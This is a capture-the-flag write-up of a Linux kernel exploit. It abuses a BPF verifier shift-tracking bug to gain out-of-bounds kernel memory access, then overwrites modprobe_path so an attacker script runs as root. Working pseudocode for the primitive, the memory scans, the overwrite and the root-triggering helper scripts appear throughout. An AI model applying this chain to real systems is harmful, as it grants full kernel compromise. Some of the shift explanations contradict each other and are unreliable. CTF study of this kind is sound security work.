# Extended eBPF - UofTCTF 2026 Writeup

**Category:** Pwn (Kernel Exploitation)
**Flag:** `uoftctf{n0n_c0ns74n7_shif7_is_700_big_0f_4n_3x73nsi0n}`

## TL;DR

Exploit a bug in the Linux kernel's BPF verifier where shift operations with non-constant amounts confuse the verifier's range tracking. Use this to get out-of-bounds read/write on physical memory, find and overwrite `modprobe_path`, then trigger it to run our script as root and read the flag.

## What is eBPF?

eBPF (extended Berkeley Packet Filter) is a technology in the Linux kernel that lets you run sandboxed programs without modifying kernel source code. It's used for things like network filtering, security monitoring, and performance tracing.

The catch? Before any BPF program runs, the kernel's **verifier** checks it to make sure it can't do anything dangerous - like accessing memory it shouldn't. But verifiers are complex, and sometimes they make mistakes...

## The Vulnerability

The bug is in how the verifier tracks the possible values of shift operations. Here's the trick:

```c
// What actually happens at runtime:
r8 = (1 << 63) >> 63;  // = 1 (all bits shifted left then right)

// What the verifier THINKS happens:
r8 = 0;  // Verifier incorrectly computes this as 0
```

When you shift `1` left by 63 bits, you get `0x8000000000000000`. Then shifting right by 63 gives you `0xFFFFFFFFFFFFFFFF` (all 1s due to arithmetic shift) or `1` depending on the shift type.

The verifier gets confused when the shift amount isn't a constant - it incorrectly concludes the result must be 0. But at runtime, we get a non-zero value!

## Building the Exploit

### Step 1: Create an OOB Primitive

We use this confusion to bypass bounds checking:

```c
// BPF pseudocode
r7 = map_value[0];        // Load value (we set this to 63)
r7 &= 0x3F;               // Mask to 6 bits (verifier sees: 0-63)
r8 = 1;
r8 <<= r7;                // 1 << 63 = 0x8000000000000000
r8 >>= 63;                // Arithmetic right shift = 0xFFFFFFFFFFFFFFFF

// Verifier thinks r8 = 0, but runtime r8 = -1 (all 1s)!

r8 &= user_offset;        // Verifier: 0 & anything = 0
                          // Runtime: -1 & offset = offset (unchanged!)

map_ptr += r8;            // Verifier: ptr + 0 = still valid
                          // Runtime: ptr + arbitrary offset = OOB access!
```

The verifier approves this because it thinks we're adding 0 to a valid pointer. But at runtime, we can access arbitrary memory!

### Step 2: Leak Physical Memory Address

BPF maps are kernel objects with metadata nearby. By reading at negative offsets from our map value, we can leak kernel pointers:

```c
// Scan backwards from our map value
for (int64_t off = -0x200; off < 0x100; off += 8) {
    uint64_t v = arb_read(off);
    // Look for physmap pointers (0xffff8xxx... to 0xffffcxxx...)
    if ((v >> 48) == 0xffff && ((v >> 44) & 0xf) >= 8) {
        // Found it! Low bits = physical address of our map
        our_phys = v & 0xFFFFFFF;
    }
}
```

The physmap is a region where the kernel maps all physical memory linearly. If we know our map's physical address, we can calculate offsets to reach ANY physical address!

### Step 3: Find modprobe_path

`modprobe_path` is a kernel variable that stores the path to the module loader (normally `/sbin/modprobe`). When you try to execute an unknown binary format, the kernel runs whatever is in `modprobe_path` **as root**.

We search physical memory for the string `/sbin/modprobe`:

```c
// "/sbin/mo" as a 64-bit little-endian value
#define MODPROBE_SIGNATURE 0x6f6d2f6e6962732fULL

for (int64_t kbase = 0x1000000; kbase <= 0x5000000; kbase += 0x200000) {
    int64_t mp_phys = kbase + 0x10be158;  // Offset from kernel base
    int64_t off = mp_phys - our_phys;

    uint64_t v = arb_read(off);
    if (v == MODPROBE_SIGNATURE) {
        // Found modprobe_path!
        modprobe_offset = off;
        break;
    }
}
```

### Step 4: Overwrite and Trigger

Now we overwrite `modprobe_path` with our own script path:

```c
// Write "/tmp/x\0\0" (little-endian)
arb_write(modprobe_offset, 0x782f706d742fULL);
```

Then trigger the modprobe mechanism:

```c
// Execute an invalid ELF - kernel will run modprobe_path
execve("/tmp/p", NULL, NULL);  // /tmp/p contains garbage bytes
```

### Step 5: Profit!

Before running the exploit, we set up helper scripts:

```bash
# /tmp/x - runs as root when modprobe is triggered
#!/bin/sh
cat /root/* /flag* > /tmp/f

# /tmp/p - invalid executable to trigger modprobe
printf '\xff\xff\xff\xff' > /tmp/p
chmod +x /tmp/p
```

After triggering, we just read `/tmp/f` to get the flag!

## The Final Exploit Flow

```
1. Create BPF map (our anchor point in kernel memory)
2. Load BPF program with verifier bypass
3. Leak physmap pointer to find our physical address
4. Search physical memory for "/sbin/modprobe"
5. Overwrite with "/tmp/x"
6. Execute /tmp/p (invalid ELF)
7. Kernel runs /tmp/x as root
8. /tmp/x writes flag to /tmp/f
9. Read /tmp/f and win!
```

## Challenges Faced

- **Physical KASLR**: Kernel's physical load address is randomized. Had to search across possible ranges.
- **Read-only pages**: Some kernel data is in read-only memory. Fortunately, we're writing through physmap which bypasses page table protections.
- **Remote timeouts**: The remote server had aggressive timeouts, requiring optimization of the search loop.
- **Different kernel offsets**: Had to try multiple possible offsets for `modprobe_path`.

## Key Takeaways

1. **Verifier bugs are powerful**: A single mistake in bounds tracking leads to full kernel compromise.
2. **The physmap is your friend**: Once you can read/write kernel memory, physmap gives you access to ALL physical memory.
3. **modprobe_path is classic**: This privilege escalation technique has been used in countless kernel exploits.

## Flag Meaning

`uoftctf{n0n_c0ns74n7_shif7_is_700_big_0f_4n_3x73nsi0n}`

Translates to: "non-constant shift is too big of an extension" - a hint that the vulnerability is in how eBPF handles non-constant shift amounts. The "extended" in "extended eBPF" refers to both the technology name and the fact that shifts can "extend" your access beyond intended bounds!

## Files

- `tiny.c` - The exploit (minimal, no libc)
- `run_tiny2.py` - Upload and execution script
- `bzImage` - Challenge kernel
- `initramfs.cpio.gz` - Root filesystem

## References

- [eBPF Verifier Documentation](https://docs.kernel.org/bpf/verifier.html)
- [Kernel Exploitation via eBPF](https://www.graplsecurity.com/post/kernel-pwning-with-ebpf-a-love-story)
- [modprobe_path Technique](https://lkmidas.github.io/posts/20210223-linux-kernel-pwn-modprobe/)
